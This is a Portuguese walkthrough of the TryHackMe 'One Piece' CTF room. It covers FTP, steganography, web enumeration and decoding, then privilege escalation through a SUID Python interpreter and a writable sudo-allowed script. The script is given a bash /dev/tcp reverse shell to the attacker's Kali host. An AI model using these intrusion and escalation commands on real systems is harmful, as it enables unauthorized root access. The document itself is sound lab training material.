# One Piece

- Sala: [TryHackMe — One Piece](https://tryhackme.com/room/ctfonepiece65)
- Categoria: exploração web e sistemas
- Técnicas: FTP anônimo, esteganografia, enumeração web, cookies, decodificação e escalada local.

## Os quatro Road Poneglyphs

Inicie a Lab Machine e use a Kali local pela VPN. Enumere FTP, SSH e HTTP com `nmap -sV -p- <IP>`. Entre no FTP como `anonymous`, ative o modo binário e liste arquivos ocultos com `ls -al`. Na árvore oculta, baixe a imagem do primeiro Poneglyph e o texto de pista. A imagem aceita extração com `steghide` sem senha.

No HTML da página principal, decodifique o comentário Base32. Ele aponta para a [lista de caminhos do Log Pose](https://github.com/1FreyR/LogPose/blob/master/LogPose.txt). Baixe-a e enumere com as extensões `php,html,txt`:

```bash
gobuster dir -u http://<IP> -w LogPose.txt -x php,html,txt
```

Na ilha descoberta, inspecione CSS, metadados da imagem apontada (`exiftool`) e cadeias em arquivos de imagem (`strings`); a pista real para a próxima ilha está nessa sequência.

Na ilha dos bolos, observe o cookie e a mensagem da página. Envie um POST com o cookie `cookie=CakeForYou` e o campo `text_input=cake` ao caminho encontrado; a resposta traz o segundo Poneglyph. Na ilha seguinte, leia o JavaScript do jogo Brain Teaser para achar o próximo Log Pose. A imagem de Kaido contém credenciais em esteganografia; teste a senha com `stegseek kaido.jpeg /usr/share/wordlists/rockyou.txt` antes de autenticar no formulário. Se precisar testar as credenciais encontradas, use Hydra com os nomes dos campos reais do formulário. O último Poneglyph está em um caminho cuja grafia é sugerida literalmente como localização “não especificada”.

Reúna os quatro textos na ordem da jornada e decodifique em camadas: Base32, Morse, binário, hexadecimal, Base58 e Base64. O resultado fornece credenciais SSH. Não inclua os Poneglyphs nem as credenciais no guia publicado.

## Laugh Tale e privilégio

Entre por SSH e leia `~/laugh_tale.txt`. Enumere SUID com `find / -perm -4000 -type f 2>/dev/null`; há um interpretador Python personalizado com SUID de outra conta. Sua opção `-c` permite executar `os.execl('/bin/sh','sh','-p')` e obter uma shell com o UID efetivo. Leia `luffy_vs_teach.txt` no diretório pessoal dessa segunda conta para responder à pergunta sobre a luta; a senha em `.password.txt` permite trocar de usuário com `su`.

Nessa conta, `sudo -l` indica permissão para `/usr/local/bin/less`. Verifique o arquivo com `file`, `ls -l` e `lsattr`: o nome imita o paginador, mas é um script gravável apenas por anexação. Acrescente ao final um comando que devolva uma shell para a Kali local, inicie o listener e execute o script com `sudo`:

```bash
echo 'bash -i >& /dev/tcp/<IP_KALI>/4455 0>&1' >> /usr/local/bin/less
# Em outro terminal da Kali: nc -lvnp 4455
sudo /usr/local/bin/less
```

Na shell recebida, confirme `id` e leia o arquivo do tesouro em `/usr/share/mysterious/`. Substitua o IP de callback pelo endereço da sua VPN; o destino deve ser alcançável pela VM. O atributo de anexação impede substituir o conteúdo anterior do script, mas permite adicionar a linha executada pelo `sudo`.

Confirme as respostas na plataforma e encerre a Lab Machine. Compare a sequência de exploração com a [análise técnica da sala](https://mhdomer.github.io/posts/TryHackMe-One-Piece-Walkthrough/) e, para a escalada final, com o [write-up do autor](https://medium.com/@1Frey/thm-official-write-up-one-piece-d4dc97a7b63e).

## Tarefa 1, pergunta 1 - Deploy the machine and hoist the sails

Inicie a Lab Machine, espere o IP e confirme que a Kali local alcança o alvo pela VPN. Marque a etapa inicial na sala.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - What is the name of the tree that contains the 1st Road Poneglyph?

No FTP anônimo, use `ls -al` para revelar a árvore oculta. O nome do diretório que contém a imagem do primeiro Poneglyph é o valor pedido. Confirme a imagem baixada com `steghide extract -sf <IMAGEM>`; a extração dispensa senha.

Resposta: Pendente de conferência na instância.

## Tarefa 2, pergunta 2 - What is the name of the 1st pirate you meet navigating the Apache Sea?

Decodifique o comentário Base32 no HTML inicial, enumere com a lista Log Pose e abra o primeiro caminho de ilha encontrado. Leia o título, o texto visível e o HTML da página; anote o primeiro pirata apresentado ali.

Resposta: Pendente de conferência na instância.

## Tarefa 2, pergunta 3 - What is the name of the 2nd island you reach navigating the Apache Sea?

Siga o Log Pose da primeira ilha. Se a pista estiver em imagem, confira CSS, metadados com `exiftool` e cadeias com `strings`. Abra o caminho resultante e leia o nome da segunda ilha no título da página.

Resposta: Pendente de conferência na instância.

## Tarefa 2, pergunta 4 - What is the name of the friend you meet navigating the Apache Sea?

Na ilha dos bolos, compare o texto da página com o cookie recebido. Faça o POST com `cookie=CakeForYou` e `text_input=cake` no caminho indicado; a resposta apresenta o personagem encontrado e o segundo Poneglyph. Registre o nome mostrado pela aplicação.

Resposta: Pendente de conferência na instância.

## Tarefa 2, pergunta 5 - What is the name of the 2nd Emperor you meet navigating the Apache Sea?

Leia o JavaScript de **Brain Teaser** para obter o próximo Log Pose. Abra a ilha indicada e confira o texto e a imagem do imperador antes de extrair as credenciais com `stegseek`. O nome exibido nessa etapa responde à pergunta.

Resposta: Pendente de conferência na instância.

## Tarefa 2, pergunta 6 - What is the hidden message of the 4 Road Poneglyphs?

Encontre o último Poneglyph no caminho cuja grafia é sugerida como localização “não especificada”. Junte os quatro textos na ordem da jornada e decodifique Base32, Morse, binário, hexadecimal, Base58 e Base64. Confira a saída de cada camada antes de aplicar a próxima; a mensagem final fornece as credenciais SSH.

Resposta: Pendente de conferência na instância.

## Tarefa 3, pergunta 1 - Who is on Laugh Tale at the same time as Luffy?

Entre por SSH com as credenciais decodificadas e leia `~/laugh_tale.txt`. O arquivo identifica quem está junto de Luffy; use o nome do texto, em vez de deduzir pela história do anime.

Resposta: Pendente de conferência na instância.

## Tarefa 3, pergunta 2 - What allowed Luffy to win the fight?

Use o interpretador Python SUID encontrado pela enumeração para acessar a conta intermediária. Leia `luffy_vs_teach.txt` no diretório pessoal dessa conta e extraia a razão da vitória descrita na frase.

Resposta: Pendente de conferência na instância.

## Tarefa 3, pergunta 3 - What is the One Piece?

Depois de usar a senha de `.password.txt` e a regra `sudo` do script `/usr/local/bin/less` conforme o procedimento acima, confirme `id` na shell obtida. Leia o arquivo do tesouro em `/usr/share/mysterious/` e envie exatamente seu conteúdo. Encerre a Lab Machine ao terminar.

Resposta: Pendente de conferência na instância.

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
